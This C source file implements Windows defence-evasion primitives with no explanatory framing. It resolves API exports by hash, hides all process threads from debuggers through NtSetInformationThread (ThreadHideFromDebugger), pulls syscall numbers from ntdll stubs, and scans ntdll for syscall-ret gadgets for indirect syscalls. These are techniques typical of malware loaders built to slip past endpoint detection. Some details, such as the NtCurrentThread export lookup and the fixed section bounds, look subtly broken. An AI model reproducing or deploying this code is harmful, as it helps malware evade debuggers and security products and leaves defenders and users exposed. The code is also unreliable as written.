#include <windows.h>
#include <stdlib.h>
#include <string.h>
#include <intrin.h>


static unsigned long _hash_string(const char* str) {
    unsigned long h = 5381;
    int c;
    while ((c = *str++)) h = ((h << 5) + h) + c;
    return h;
}

static void* _resolve_export(void* module, unsigned long hash_target) {
    if (!module) return 0;

    unsigned char* base = (unsigned char*)module;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));
        if (_hash_string((const char*)name_addr) == hash_target) {
            unsigned short ord = ords_ptr[i];
            return (void*)(base + *(unsigned int*)(funcs_ptr + (ord * 4)));
        }
    }

    return 0;
}


static int _get_current_thread_id(void) {
    int tid = 0;
    __asm__ (
        "call _get_tid\n\t"
        "jmp skip_tid\n\t"
        "_get_tid:\n\t"
        "movl %%fs:0x24, %%eax\n\t"
        "movl %%eax, %0\n\t"
        "ret\n\t"
        "skip_tid:\n\t"
        : "=r" (tid)
    );
    return tid;
}

typedef int (NTAPI *fn_set_thread_info)(void*, int, void*, unsigned long);

static fn_set_thread_info _get_ntset_thread_info(void) {
    void* ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return 0;

    return (fn_set_thread_info)GetProcAddress((HMODULE)ntdll, "NtSetInformationThread");
}

static void* _get_current_process(void) {
    return (void*)-1;
}

static void* _get_current_thread_handle(void) {
    void* handle = 0;
    typedef void* (NTAPI *fn_get_current)(void);
    fn_get_current get_current = (fn_get_current)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtCurrentThread");
    if (get_current) handle = get_current();
    if (!handle) handle = GetCurrentThread();
    return handle;
}


int _hide_current_thread(void) {
    fn_set_thread_info set_info = _get_ntset_thread_info();
    if (!set_info) return 0;

    void* thread_handle = _get_current_thread_handle();
    if (!thread_handle) return 0;

    int hide_flag = 1;
    int status = set_info(thread_handle, 0x11, &hide_flag, sizeof(hide_flag));

    if (status < 0) {
        int hide_flag_alt = 0x11;
        status = set_info(thread_handle, 0x11, &hide_flag_alt, 1);
    }

    return status >= 0 ? 1 : 0;
}

int _hide_all_threads(void) {
    typedef int (NTAPI *fn_get_threads)(void*, void*, unsigned long, unsigned long*);
    fn_get_threads get_threads = (fn_get_threads)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtGetNextThread");

    if (!get_threads) {
        _hide_current_thread();
        return 1;
    }

    void* process = _get_current_process();
    void* thread = 0;

    while (1) {
        void* next_thread = 0;
        int status = get_threads(process, thread, 0, &next_thread);

        if (status < 0 || !next_thread) break;

        fn_set_thread_info set_info = _get_ntset_thread_info();
        if (set_info) {
            int hide_flag = 1;
            set_info(next_thread, 0x11, &hide_flag, sizeof(hide_flag));
        }

        if (thread) {
            typedef int (NTAPI *fn_close)(void*);
            fn_close close_fn = (fn_close)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtClose");
            if (close_fn) close_fn(thread);
        }

        thread = next_thread;
    }

    if (thread) {
        typedef int (NTAPI *fn_close)(void*);
        fn_close close_fn = (fn_close)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtClose");
        if (close_fn) close_fn(thread);
    }

    return 1;
}

int _unhide_threads(void) {
    fn_set_thread_info set_info = _get_ntset_thread_info();
    if (!set_info) return 0;

    void* thread = _get_current_thread_handle();
    if (!thread) return 0;

    int unhide_flag = 0;
    int status = set_info(thread, 0x11, &unhide_flag, sizeof(unhide_flag));

    return status >= 0 ? 1 : 0;
}


int _resolve_ssn(void* ntdll, const char* func_name, unsigned short* ssn) {
    if (!ntdll || !func_name || !ssn) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));

        int match = 1;
        unsigned int j = 0;
        while (func_name[j] && name_addr[j]) {
            if (func_name[j] != name_addr[j]) {
                match = 0;
                break;
            }
            j++;
        }

        if (!match || func_name[j] != 0 || name_addr[j] != 0) continue;

        unsigned short ord = ords_ptr[i];
        unsigned char* func_addr = base + *(unsigned int*)(funcs_ptr + (ord * 4));

        unsigned char opcode_1 = func_addr[0];
        unsigned char opcode_2 = func_addr[1];

        if (opcode_1 == 0x4C && opcode_2 == 0x8B) {
            unsigned char ssn_byte = func_addr[4];
            unsigned char check_byte = func_addr[5];

            if (check_byte == 0xC3 || (check_byte == 0x90 && func_addr[6] == 0xC3)) {
                *ssn = (unsigned short)ssn_byte;
                return 1;
            }
        }
    }

    return 0;
}


void** _build_gadget_pool(void* ntdll, unsigned int* count) {
    if (!ntdll || !count) return 0;

    void** pool = (void**)malloc(256 * sizeof(void*));
    if (!pool) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned char* text_start = base + 0x1000;
    unsigned char* text_end = base + 0x100000;
    unsigned int found = 0;

    for (unsigned char* ptr = text_start; ptr < text_end - 2; ptr++) {
        if (ptr[0] == 0x0F && ptr[1] == 0x05 && ptr[2] == 0xC3) {
            if (found < 256) {
                pool[found] = (void*)ptr;
                found++;
            }
        }
    }

    *count = found;
    return pool;
}
